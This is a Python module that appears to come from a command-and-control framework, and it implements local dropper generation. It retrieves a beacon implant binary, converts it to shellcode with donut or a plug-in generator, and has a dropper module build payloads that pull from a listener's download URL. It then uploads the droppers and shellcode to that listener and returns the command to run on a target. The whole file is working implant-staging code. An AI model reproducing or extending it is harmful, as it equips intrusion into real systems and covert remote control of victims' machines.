"""Qt-free execution of installed local dropper generators.

No generator is loaded or invoked at import time. Callers supply the installed
modules, TeamServer operations, and shellcode builder explicitly.
"""

from __future__ import annotations

import os
import subprocess
import sys
from dataclasses import dataclass
from enum import Enum
from pathlib import Path
from threading import Lock
from typing import Any, Callable, Sequence

from .grpc_status import is_response_ok, response_message


DONUT_SHELLCODE_FILE = "loader.bin"
MODULE_SHELLCODE_FILE = "finalShellcode.bin"
_generation_lock = Lock()


class GenerationErrorKind(str, Enum):
    VALIDATION = "validation"
    LISTENER = "listener"
    BEACON = "beacon"
    SHELLCODE = "shellcode"
    GENERATOR = "generator"
    FILE = "file"
    UPLOAD = "upload"
    INTERNAL = "internal"


@dataclass(frozen=True, slots=True)
class GenerationError:
    kind: GenerationErrorKind
    message: str


@dataclass(frozen=True, slots=True)
class GenerateDropperRequest:
    module: str
    download_listener_hash: str
    beacon_listener_hash: str
    shellcode_generator: str = "donut"
    target_arch: str = "x64"
    additional_args: tuple[str, ...] = ()
    work_directory: Path | None = None


@dataclass(frozen=True, slots=True)
class GenerateDropperResult:
    execution_command: str = ""
    hosted_files: tuple[str, ...] = ()
    target_os: str = ""
    error: GenerationError | None = None

    @property
    def ok(self) -> bool:
        return self.error is None


def normalize_windows_arch(arch: str) -> str:
    aliases = {"amd64": "x64", "x86_64": "x64", "i386": "x86", "i686": "x86", "aarch64": "arm64"}
    normalized = str(arch or "").lower()
    normalized = aliases.get(normalized, normalized)
    return normalized if normalized in {"x86", "x64", "arm64"} else ""


def donut_arch_value(arch: str) -> int:
    return {"x86": 1, "x64": 2, "arm64": 4}.get(arch, 2)


def make_beacon_file_path(target_os: str, target_arch: str) -> str:
    return f"./Beacon-{target_arch}.exe" if target_os.lower() == "windows" else "./Beacon-linux"


def create_donut_shellcode(beacon_file_path: str, beacon_arg: str, target_arch: str,
                           output_path: str = DONUT_SHELLCODE_FILE) -> str:
    """Use a subprocess because some donut builds may crash on unsupported input."""
    output_path = os.path.abspath(output_path)
    if os.path.exists(output_path):
        os.remove(output_path)
    code = r"""
import os
import sys
import donut

result = donut.create(file=sys.argv[1], params=sys.argv[2], arch=int(sys.argv[3]))
output_path = sys.argv[4]
if isinstance(result, bytes) and result:
    with open(output_path, "wb") as output:
        output.write(result)
elif isinstance(result, bytearray) and result:
    with open(output_path, "wb") as output:
        output.write(bytes(result))
elif not os.path.isfile(output_path):
    raise RuntimeError("donut.create did not return shellcode and did not create the output file")
"""
    completed = subprocess.run(
        [sys.executable, "-c", code, beacon_file_path, beacon_arg,
         str(donut_arch_value(target_arch)), output_path],
        cwd=os.getcwd(), capture_output=True, text=True,
    )
    if completed.returncode < 0:
        return f"Donut shellcode generation crashed with signal {-completed.returncode}."
    if completed.returncode != 0:
        detail = completed.stderr.strip() or completed.stdout.strip() or f"exit code {completed.returncode}"
        return "Donut shellcode generation failed: " + detail
    if not os.path.isfile(output_path) or os.path.getsize(output_path) == 0:
        return "Donut shellcode generation failed: output shellcode is missing or empty."
    return ""


def _failure(kind: GenerationErrorKind, message: str, hosted_files: Sequence[str] = ()) -> GenerateDropperResult:
    return GenerateDropperResult(hosted_files=tuple(hosted_files), error=GenerationError(kind, message))


class LocalGenerationService:
    def __init__(self, operations: Any, dropper_modules: Sequence[Any], shellcode_modules: Sequence[Any],
                 donut_builder: Callable[[str, str, str], str] = create_donut_shellcode):
        self.operations = operations
        self.dropper_modules = dropper_modules
        self.shellcode_modules = shellcode_modules
        self.donut_builder = donut_builder

    def generate(self, request: GenerateDropperRequest) -> GenerateDropperResult:
        if not isinstance(request, GenerateDropperRequest):
            return _failure(GenerationErrorKind.VALIDATION, "Expected a GenerateDropperRequest.")
        strings = (request.module, request.download_listener_hash, request.beacon_listener_hash,
                   request.shellcode_generator, request.target_arch)
        if any(not isinstance(value, str) or not value.strip() for value in strings):
            return _failure(GenerationErrorKind.VALIDATION, "Module, listeners, generator and architecture are required.")
        if not isinstance(request.additional_args, (tuple, list)) or any(
                not isinstance(arg, str) for arg in request.additional_args):
            return _failure(GenerationErrorKind.VALIDATION, "additional_args must contain only strings.")
        if request.work_directory is not None and not isinstance(request.work_directory, Path):
            return _failure(GenerationErrorKind.VALIDATION, "work_directory must be a Path.")
        arch = normalize_windows_arch(request.target_arch)
        if not arch:
            return _failure(GenerationErrorKind.VALIDATION, "Unsupported target architecture.")
        module = next((item for item in self.dropper_modules
                       if getattr(item, "__name__", "").casefold() == request.module.casefold()), None)
        if module is None:
            return _failure(GenerationErrorKind.VALIDATION, "Dropper module is not installed.")
        shellcode_module = None
        if request.shellcode_generator.casefold() != "donut":
            shellcode_module = next((item for item in self.shellcode_modules
                                     if getattr(item, "__name__", "").casefold() == request.shellcode_generator.casefold()), None)
            if shellcode_module is None:
                return _failure(GenerationErrorKind.VALIDATION, "Shellcode generator is not installed.")
        workspace = request.work_directory or Path.cwd()
        if not workspace.is_dir():
            return _failure(GenerationErrorKind.VALIDATION, "work_directory does not exist.")

        with _generation_lock:
            previous_directory = Path.cwd()
            try:
                os.chdir(workspace)
                return self._generate(request, module, shellcode_module, arch)
            except Exception as exc:
                return _failure(GenerationErrorKind.INTERNAL, str(exc))
            finally:
                os.chdir(previous_directory)

    def _generate(self, request: GenerateDropperRequest, module: Any,
                  shellcode_module: Any | None, arch: str) -> GenerateDropperResult:
        try:
            download = self.operations.get_listener_info(request.download_listener_hash)
        except Exception as exc:
            return _failure(GenerationErrorKind.LISTENER, str(exc))
        if not is_response_ok(download):
            return _failure(GenerationErrorKind.LISTENER, response_message(download, "Download listener unavailable."))
        scheme_download = str(download.type).lower()
        if scheme_download not in {"http", "https"} or not download.download_uri:
            return _failure(GenerationErrorKind.LISTENER, "Download listener must be of type http or https.")
        if request.beacon_listener_hash == request.download_listener_hash:
            beacon_listener = download
        else:
            try:
                beacon_listener = self.operations.get_listener_info(request.beacon_listener_hash)
            except Exception as exc:
                return _failure(GenerationErrorKind.LISTENER, str(exc))
            if not is_response_ok(beacon_listener):
                return _failure(GenerationErrorKind.LISTENER, response_message(beacon_listener, "Beacon listener unavailable."))

        try:
            target_os = str(getattr(module, "getTargetOsExploration", lambda: "windows")()).lower()
        except AttributeError:
            target_os = "windows"
        except Exception as exc:
            return _failure(GenerationErrorKind.GENERATOR, str(exc))
        if target_os not in {"windows", "linux"}:
            return _failure(GenerationErrorKind.GENERATOR, "Generator returned an unsupported target OS.")
        if target_os != "windows" and shellcode_module is None:
            return _failure(GenerationErrorKind.VALIDATION,
                            "Donut accepts Windows PE inputs only; select a Linux-compatible shellcode generator.")
        try:
            binary = self.operations.get_beacon_binary(
                request.beacon_listener_hash, target_os, arch if target_os == "windows" else "")
        except Exception as exc:
            return _failure(GenerationErrorKind.BEACON, str(exc))
        if not is_response_ok(binary):
            return _failure(GenerationErrorKind.BEACON, response_message(binary, "Beacon binary unavailable."))
        beacon_file_path = make_beacon_file_path(target_os, arch)
        try:
            Path(beacon_file_path).write_bytes(bytes(binary.data))
        except (OSError, TypeError, ValueError) as exc:
            return _failure(GenerationErrorKind.FILE, str(exc))
        beacon_arg = f"{beacon_listener.address} {beacon_listener.port}"
        if str(beacon_listener.type).lower() in {"http", "https"}:
            beacon_arg += f" {beacon_listener.type}"
        download_url = (f"{scheme_download}://{download.address}:{download.port}/"
                        f"{str(download.download_uri).lstrip('/')}")

        raw_shellcode = ""
        if shellcode_module is None:
            try:
                error = self.donut_builder(beacon_file_path, beacon_arg, arch)
            except Exception as exc:
                return _failure(GenerationErrorKind.SHELLCODE, str(exc))
            if error:
                return _failure(GenerationErrorKind.SHELLCODE, str(error))
            raw_shellcode = DONUT_SHELLCODE_FILE
        else:
            try:
                shellcode_module.buildLoaderShellcode(beacon_file_path, "", beacon_arg, 3)
            except Exception as exc:
                return _failure(GenerationErrorKind.SHELLCODE, str(exc))
            raw_shellcode = MODULE_SHELLCODE_FILE
        try:
            generated = module.generatePayloadsExploration(
                "", "", raw_shellcode, download_url, list(request.additional_args))
        except Exception as exc:
            return _failure(GenerationErrorKind.GENERATOR, str(exc))
        if not isinstance(generated, (tuple, list)) or len(generated) != 3:
            return _failure(GenerationErrorKind.GENERATOR, "Generator returned an invalid result.")
        dropper_paths, shellcode_paths, command = generated
        if not isinstance(dropper_paths, (tuple, list)) or not isinstance(shellcode_paths, (tuple, list)):
            return _failure(GenerationErrorKind.GENERATOR, "Generator returned invalid file lists.")

        hosted_files: list[str] = []
        for path in (*dropper_paths, *shellcode_paths):
            try:
                filename = Path(path).name
                data = Path(path).read_bytes()
            except (OSError, TypeError, ValueError):
                return _failure(GenerationErrorKind.FILE, "File doesn't exist.", hosted_files)
            try:
                upload = self.operations.upload_listener_file(request.download_listener_hash, filename, data)
            except Exception as exc:
                return _failure(GenerationErrorKind.UPLOAD, str(exc), hosted_files)
            if not is_response_ok(upload):
                return _failure(GenerationErrorKind.UPLOAD, response_message(upload, "Upload failed."), hosted_files)
            hosted_files.append(filename)
        return GenerateDropperResult(str(command), tuple(hosted_files), target_os)
